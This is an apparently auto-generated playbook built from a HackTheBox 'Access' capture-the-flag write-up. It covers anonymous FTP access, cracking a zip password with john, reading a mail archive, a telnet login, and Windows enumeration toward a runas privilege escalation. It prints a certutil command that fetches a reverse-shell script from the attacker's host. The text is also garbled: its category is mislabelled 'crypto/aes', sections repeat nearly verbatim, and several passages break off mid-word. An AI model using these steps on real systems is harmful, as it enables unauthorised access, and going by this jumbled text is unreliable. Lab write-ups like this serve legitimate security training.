# Access

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-36351F5398416D30`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Access/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Access/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Access machine, you'll learn: Enumerating FTP, privilege escalation via RunAs, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Access machine, you'll learn: Enumerating FTP, privilege escalation via RunAs, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Access and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- FTP on Port 21
- FTP on Port 21 (command 2)
- FTP on Port 21 (command 3)

## Tools

netcat, python, file, john, radare2

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|19:50:54(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|19:53:00(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON  VERSION
21/tcp open  ftp     syn-ack Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: PASV failed: 425 Cannot open data connection.
| ftp-syst: 
|_  SYST: Windows_NT
23/tcp open  telnet? syn-ack
80/tcp open  http    syn-ack Microsoft IIS httpd 7.5
|_http-title: MegaCorp
|_http-server-header: Microsoft-IIS/7.5
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

### analysis: FTP on Port 21

Try anonymous (guest) login: We can login as anonymous!! And we can see there are 2 directory: Inside Backups\ directory, there's a file called backup.mdb, in Engineer\, a file called Access Control.zip exisit. Let's get them: Access Control.zip: Ahh... It needs password to extract it. We could try to crack the password via zip2john and john: But nope... How about the backup.mdb? It's a Microsoft Access Database file. Let's transfer it to a Windows machine and open it: In table auth_user, we can

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|19:53:00(HKT)]
└> ftp $RHOSTS
Connected to {target_ip}.
220 Microsoft FTP Service
Name ({target_ip}:siunam): anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp> dir
200 PORT command successful.
125 Data connection already open; Transfer starting.
08-23-18  09:16PM                 Backups
08-24-18  10:00PM                 Engineer
226 Transfer complete.
```

**Expected:** ftp> dir Backups
[...]
08-23-18  09:16PM              5652480 backup.mdb
[...]
ftp> dir Engineer
[...]
08-24-18  01:16AM                10870 Access Control.zip
...
ftp> binary 
200 Type set to I.
ftp> cd Backups
250 CWD command successful.
ftp> get backup.mdb
[...]
ftp> cd ../Engineer
250 CWD command successful.
ftp> get Access\ Control.zip
[...]
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:01:24(HKT)]
└> zip2john Access\ Control.zip > access_control.hash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:01:45(HKT)]
└> john --wordlist=/usr/share/wordlists/rockyou.txt access_control.hash 
[...]
Session completed.
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:13:49(HKT)]
└> john --wordlist=password.txt access_control.hash 
[...]
{Redacted} (Access Control.zip/Access Control.pst)
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:21:07(HKT)]
└> mkdir access_control_emails
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:21:21(HKT)]
└> readpst -D -M -b -e -o access_control_emails Access\ Control.pst 
Opening PST file and indexes...
Processing Folder "Deleted Items"
	"Access Control" - 2 items done, 0 items skipped.
┌[si

### analysis: FTP on Port 21 (command 2)

Try anonymous (guest) login: We can login as anonymous!! And we can see there are 2 directory: Inside Backups\ directory, there's a file called backup.mdb, in Engineer\, a file called Access Control.zip exisit. Let's get them: Access Control.zip: Ahh... It needs password to extract it. We could try to crack the password via zip2john and john: But nope... How about the backup.mdb? It's a Microsoft Access Database file. Let's transfer it to a Windows machine and open it: In table auth_user, we can

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|19:58:09(HKT)]
└> file Access\ Control.zip backup.mdb
Access Control.zip: Zip archive data, at least v2.0 to extract, compression method=AES Encrypted
backup.mdb:         Microsoft Access Database
```

**Expected:** ftp> dir Backups
[...]
08-23-18  09:16PM              5652480 backup.mdb
[...]
ftp> dir Engineer
[...]
08-24-18  01:16AM                10870 Access Control.zip
...
ftp> binary 
200 Type set to I.
ftp> cd Backups
250 CWD command successful.
ftp> get backup.mdb
[...]
ftp> cd ../Engineer
250 CWD command successful.
ftp> get Access\ Control.zip
[...]
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:01:24(HKT)]
└> zip2john Access\ Control.zip > access_control.hash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:01:45(HKT)]
└> john --wordlist=/usr/share/wordlists/rockyou.txt access_control.hash 
[...]
Session completed.
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:13:49(HKT)]
└> john --wordlist=password.txt access_control.hash 
[...]
{Redacted} (Access Control.zip/Access Control.pst)
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:21:07(HKT)]
└> mkdir access_control_emails
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:21:21(HKT)]
└> readpst -D -M -b -e -o access_control_emails Access\ Control.pst 
Opening PST file and indexes...
Processing Folder "Deleted Items"
	"Access Control" - 2 items done, 0 items skipped.
┌[si

### analysis: FTP on Port 21 (command 3)

Try anonymous (guest) login: We can login as anonymous!! And we can see there are 2 directory: Inside Backups\ directory, there's a file called backup.mdb, in Engineer\, a file called Access Control.zip exisit. Let's get them: Access Control.zip: Ahh... It needs password to extract it. We could try to crack the password via zip2john and john: But nope... How about the backup.mdb? It's a Microsoft Access Database file. Let's transfer it to a Windows machine and open it: In table auth_user, we can

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:00:38(HKT)]
└> 7z x Access\ Control.zip

7-Zip [64] 16.02 : Copyright (c) 1999-2016 Igor Pavlov : 2016-05-21
p7zip Version 16.02 (locale=en_US.UTF-8,Utf16=on,HugeFiles=on,64 bits,128 CPUs Intel(R) Core(TM) i7-7700 CPU @ 3.60GHz (906E9),ASM,AES-NI)

Scanning the drive for archives:
1 file, 10870 bytes (11 KiB)

Extracting archive: Access Control.zip
--
Path = Access Control.zip
Type = zip
Physical Size = 10870

Enter password (will not be echoed):
ERROR: Wrong password : <REDACTED_SECRET> Control.pst

Sub items Errors: 1

Archives with Errors: 1

Sub items Errors: 1
```

**Expected:** ftp> dir Backups
[...]
08-23-18  09:16PM              5652480 backup.mdb
[...]
ftp> dir Engineer
[...]
08-24-18  01:16AM                10870 Access Control.zip
...
ftp> binary 
200 Type set to I.
ftp> cd Backups
250 CWD command successful.
ftp> get backup.mdb
[...]
ftp> cd ../Engineer
250 CWD command successful.
ftp> get Access\ Control.zip
[...]
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:01:24(HKT)]
└> zip2john Access\ Control.zip > access_control.hash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:01:45(HKT)]
└> john --wordlist=/usr/share/wordlists/rockyou.txt access_control.hash 
[...]
Session completed.
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:13:49(HKT)]
└> john --wordlist=password.txt access_control.hash 
[...]
{Redacted} (Access Control.zip/Access Control.pst)
...
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:21:07(HKT)]
└> mkdir access_control_emails
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:21:21(HKT)]
└> readpst -D -M -b -e -o access_control_emails Access\ Control.pst 
Opening PST file and indexes...
Processing Folder "Deleted Items"
	"Access Control" - 2 items done, 0 items skipped.
┌[si

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: Home page: Nothing weird. Then I tried to enumerate hidden directory and file in here, nothing weird.

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|19:53:00(HKT)]
└> echo "$RHOSTS access.htb" | sudo tee -a /etc/hosts
```

### exploitation: Initial Foothold

Armed with above information, we now gathered some credentials. Since Telnet service is opened, we can try to use the above credentials to login: I'm user security in host access! user.txt:

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Access)-[2023.05.26|20:25:03(HKT)]
└> telnet $RHOSTS --user=security
Trying {target_ip}...
Connected to {target_ip}.
Escape character is '^]'.

Welcome to Microsoft Telnet Service

password:

<REDACTED_SECRET>
Microsoft Telnet Server.
*===============================================================
C:\Users\security>whoami && ipconfig /all
access\security

Windows IP Configuration

   Host Name . . . . . . . . . . . . : ACCESS
   Primary Dns Suffix  . . . . . . . :
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No

Ethernet adapter Local Area Connection:

   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : Intel(R) PRO/1000 MT Network Connection
   Physical Address. . . . . . . . . : 00-50-56-B9-B6-F5
   DHCP Enabled. . . . . . . . . . . : Yes
   Autoconfiguration Enabled . . . . : Yes
   IPv6 Address. . . . . . . . . . . : dead:beef::34a7:e482:9766:c9c(Preferred)
   Link-local IPv6 Address . . . . . : fe80::34a7:e482:9766:c9c%11(Preferred)
   IPv4 Address. . . . . . . . . . . : {target_ip}(Preferred)
   Subnet Mask . . . . . . . . . . . : {target_ip}
   Default Gateway . . . . . . . . . : {target_ip}
   DNS Servers . . . . . . . . . . . : fec0:0:0:ffff::1%1
                                       fec0:0:0:ffff::2%1
                                       fec0:0:0:ffff::3%1
   NetBIOS over Tcpip. . . . . . . . : Enabled

Tunnel adapter isatap.{851F7B02-1B91-4636-BB2A-AAC45E5735BC}:

   Media State . . . . . . . . . . . : Media disconnected
   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : Microsoft ISATAP Adapter
   Physical Address. . . . . . . . . : 00-00-00-00-00-00-00-E0
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
```

**Expected:** C:\Users\security>cd desktop

C:\Users\security\Desktop>type user.txt
{Redacted}

C:\Users\security\Desktop>ipconfig

Windows IP Configuration

Ethernet adapter Local Area Connection:

   Connection-specific DNS Suffix  . : 
   IPv6 Address. . . . . . . . . . . : dead:beef::34a7:e482:9766:c9c
   Link-local IPv6 Address . . . . . : fe80::34a7:e482:9766:c9c%11
   IPv4 Address. . . . . . . . . . . : {target_ip}
   Subnet Mask . . . . . . . . . . . : {target_ip}
   Default Gateway . . . . . . . . . : {target_ip}

Tunnel adapter isatap.{851F7B02-1B91-4636-BB2A-AAC45E5735BC}:

   Media State . . . . . . . . . . . : Media disconnected
   Connection-specific DNS Suffix  . :

### analysis: `access\security` to `access\Administrator`

Let's enumerate the machine! systeminfo:

**Expected:** C:\Users\security\Desktop>systeminfo

Host Name:                 ACCESS
OS Name:                   Microsoft Windows Server 2008 R2 Standard 
OS Version:                6.1.7600 N/A Build 7600
[...]
System Type:               x64-based PC
[...]

### analysis: Rooted

root.txt: This machine is x64 Windows Server 2008 R2 Standard 6.1.7600 N/A Build 7600. Check security user: Nothing weird. Check local users: There are 2 local users: engineer, security. Check user engineer: It's in the Users local group member. Check stored credentials on the machine: Oh! We found something. This machine stored user Administrator's credentials!!* Which means we can use runas to escalate our privilege to Administrator!! To escalate our privilege to Administrator, we can: Transfe

```bash
C:\Users\security\Desktop>systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
OS Name:                   Microsoft Windows Server 2008 R2 Standard
OS Version:                6.1.7600 N/A Build 7600
System Type:               x64-based PC
```

**Expected:** C:\Users\security\Desktop>net user "engineer"
User name                    engineer
Full Name                    engineer
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
C:\Users\security\Desktop>certutil -urlcache -f http://{target_ip}/revshell.ps1 revshell.ps1
[...]
C:\Users\security\Desktop>dir revshell.ps1
[...]
05/26/2023  01:56 PM             1,347 revshell.ps1

### analysis: Rooted (command 2)

root.txt: This machine is x64 Windows Server 2008 R2 Standard 6.1.7600 N/A Build 7600. Check security user: Nothing weird. Check local users: There are 2 local users: engineer, security. Check user engineer: It's in the Users local group member. Check stored credentials on the machine: Oh! We found something. This machine stored user Administrator's credentials!!* Which means we can use runas to escalate our privilege to Administrator!! To escalate our privilege to Administrator, we can: Transfe

```bash
C:\Users\security\Desktop>whoami /all

USER INFORMATION
----------------

User Name       SID
=============== ==========================================
access\security S-1-5-21-953262931-566350628-63446256-1001

GROUP INFORMATION
-----------------

Group Name                             Type             SID                                        Attributes
====================================== ================ ========================================== ==================================================
Everyone                               Well-known group S-1-1-0                                    Mandatory group, Enabled by default, Enabled group
ACCESS\TelnetClients                   Alias            S-1-5-21-953262931-566350628-63446256-1000 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                               Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4                                    Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                Mandatory group, Enabled by default, Enabled group

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

**Expected:** C:\Users\security\Desktop>net user "engineer"
User name                    engineer
Full Name                    engineer
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
C:\Users\security\Desktop>certutil -urlcache -f http://{target_ip}/revshell.ps1 revshell.ps1
[...]
C:\Users\security\Desktop>dir revshell.ps1
[...]
05/26/2023  01:56 PM             1,347 revshell.ps1

### analysis: Rooted (command 3)

root.txt: This machine is x64 Windows Server 2008 R2 Standard 6.1.7600 N/A Build 7600. Check security user: Nothing weird. Check local users: There are 2 local users: engineer, security. Check user engineer: It's in the Users local group member. Check stored credentials on the machine: Oh! We found something. This machine stored user Administrator's credentials!!* Which means we can use runas to escalate our privilege to Administrator!! To escalate our privilege to Administrator, we can: Transfe

```bash
C:\Users\security\Desktop>net user

User accounts for \\ACCESS

-------------------------------------------------------------------------------
Administrator            engineer                 Guest
security
```

**Expected:** C:\Users\security\Desktop>net user "engineer"
User name                    engineer
Full Name                    engineer
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
C:\Users\security\Desktop>certutil -urlcache -f http://{target_ip}/revshell.ps1 revshell.ps1
[...]
C:\Users\security\Desktop>dir revshell.ps1
[...]
05/26/2023  01:56 PM             1,347 revshell.ps1

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Access/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Access/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
